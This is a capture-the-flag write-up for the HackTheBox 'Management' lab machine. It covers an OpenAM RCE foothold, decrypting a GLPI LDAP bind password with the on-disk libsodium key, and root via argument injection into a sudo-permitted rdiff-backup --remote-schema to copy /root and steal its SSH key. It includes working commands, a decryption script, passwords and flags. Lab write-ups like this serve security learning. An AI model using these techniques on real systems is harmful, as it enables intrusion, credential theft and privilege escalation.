---
title: "HackTheBox — Management"
machine: "Management"
image: /machines/management.png
platform: "HackTheBox"
difficulty: "Easy"
os: "Linux"
season: "Season 12"
date: "2026-09-12"
tags: ["openam", "glpi", "libsodium", "rdiff-backup", "cve-2026-33439"]
summary: "OpenAM SSO RCE → GLPI DB creds decrypted with the on-disk libsodium key → SSH as owen → a sudo rdiff-backup --remote-schema injection for root."
repo: "https://github.com/giuskywalkerxyz/htb-writeups-retired/tree/main/Management"
downloads:
  - label: "Management — checklist & GLPI helper"
    description: "Exact GLPI ciphertext, owen password, decrypt PHP snippet and rdiff-backup root command."
    filename: "management-scripts.zip"
    url: "/writeups/management/management-scripts.zip"
    size: 2242
    files:
      - "management-scripts/README.md"
      - "management-scripts/decrypt_glpi.php"
      - "management-scripts/rdiff_root.sh"
---

## Overview

```
OpenAM 16.0.5 SSO → RCE (CVE-2026-33439) → service shell → GLPI DB creds →
libsodium decrypt (glpicrypt.key) → owen's password → SSH (user) →
sudo rdiff-backup (--remote-schema injection) → /root → id_ed25519 → root
```

## Flags

Captured on the live instance:

- **user.txt** (`/home/owen/user.txt`): `b4355b3119a51ca4c71b4c509d23d379`
- **root.txt** (`/root/root.txt`): `142eb6faf804bcc2197113bbcaf99155`

## 1. Recon

Exposed services: **22** (SSH), **80** (HTTP), **443** (HTTPS); the engagement instance was
`10.129.140.246`. Nmap reveals the virtual hosts `management.htb` and `sso.management.htb` — add both
to `/etc/hosts`.

## 2. Web enumeration

- `management.htb` is a static landing page with nothing useful.
- The "Client login" link redirects to `sso.management.htb`, an **OpenAM** login portal. Default credentials fail.
- The page source leaks the version: **OpenAM 16.0.5**.

## 3. Foothold — OpenAM RCE

- OpenAM 16.0.5 maps to **CVE-2026-33439** (advisory `GHSA-2cqq-rpvq-g5qj`).
- Public PoC: `infernosalex/CVE-2026-33439-Python-PoC`.
- The payload is a named-pipe reverse shell (`mkfifo` + `nc`); catch it with a `nc` listener on your `tun0` IP.
- Stabilise the shell:
  ```bash
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  # Ctrl-Z
  stty raw -echo; fg
  ```

## 4. Post-exploitation enumeration

- LinPEAS (run from `/tmp`) flags **GLPI** and **OpenAM** config files under `/opt`.
- **MySQL** is listening locally on `127.0.0.1:3306`.

## 5. Credential harvesting (GLPI)

- The GLPI config under `/opt/glpi/config` holds the database credentials (DB `glpidb`, user `glpi`).
- Interesting tables: `glpi_users`, `glpi_authldaps`, `glpi_authmails`, `glpi_mailcollectors`.
- `glpi_authldaps` has a **"Management Directory"** entry with an **encrypted** bind password.
- GLPI encrypts these values with **libsodium XChaCha20-Poly1305**. The 52-byte blob splits into a 24-byte nonce followed by the ciphertext + MAC.

## 6. Decrypt → owen's password

- The key lives at `/opt/glpi/config/glpicrypt.key`.
- Recover the plaintext with a short PHP one-liner (logic mirrors `GLPIKey.php`, branch 11.0 of the glpi-project repo):
  ```php
  <?php
  $key = trim(file_get_contents('/opt/glpi/config/glpicrypt.key'));
  // glpi_authldaps bind password for "Management Directory" (52-byte blob: 24-byte nonce + 28 bytes)
  $blob = base64_decode('avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==');
  $nonce = substr($blob, 0, SODIUM_CRYPTO_AEAD_XCHACHA20POLY1305_IETF_NPUBBYTES);
  $cipher = substr($blob, SODIUM_CRYPTO_AEAD_XCHACHA20POLY1305_IETF_NPUBBYTES);
  // GLPI's sodiumEncrypt passes the nonce as AAD as well.
  echo sodium_crypto_aead_xchacha20poly1305_ietf_decrypt($cipher, $nonce, $nonce, $key), "\n";
  ```

- The plaintext is **`WpczC40GhTbk`**. It works for **SSH as `owen`**:

  ```bash
  ssh owen@10.129.140.246 'id; cat ~/user.txt'
  ```

- The GLPI database password from `/opt/glpi/config/config_db.php` is `8rhu0L6Pw4Y7` (`glpi` / `glpidb`).

## 7. Privilege escalation — rdiff-backup `--remote-schema`

`sudo -l` for owen:

```
(root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
```

The target runs **rdiff-backup 2.2.6**, so the remote-schema placeholder is `{h}` (not the older `%s`) and the client uses the `backup` action verb.

**The trick.** The trailing `*` in the sudoers rule lets us append arbitrary arguments. The *host* portion of a remote path (`host::path`) is substituted into `{h}` **unquoted**, so we can smuggle a second `--restrict-path /` that overrides the intended `/opt/backup` (last one wins) — while keeping the exact prefix the sudoers rule requires:

```bash
rdiff-backup \
  --remote-schema 'sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only {h}' \
  backup '--restrict-path / --restrict-mode read-only'::/root /tmp/root_backup
```

This mirrors `/root` into `/tmp/root_backup` (now readable as owen), exposing `root.txt` and `.ssh/id_ed25519`. Log in with the key:

```bash
chmod 600 /tmp/root_backup/.ssh/id_ed25519
ssh -i /tmp/root_backup/.ssh/id_ed25519 root@10.129.140.246 'id; cat /root/root.txt'
# uid=0(root)
```

## Lessons

- `--remote-schema` is argument/command injection whenever the `{h}`/host field is unsanitised; combined with a wildcard in sudoers it's a clean root.
- Mind the binary version before building the payload: `%s` (rdiff-backup 1.x) vs `{h}` (2.x).
- Recurring pattern: an encrypted secret in a DB + its key on disk + the app's own source showing how to decrypt it.

## References

- Base writeup: <https://hackmd.io/@tranmanhtan/H1W_mzTFzx>
- rdiff-backup docs / GTFOBins — `--remote-schema`
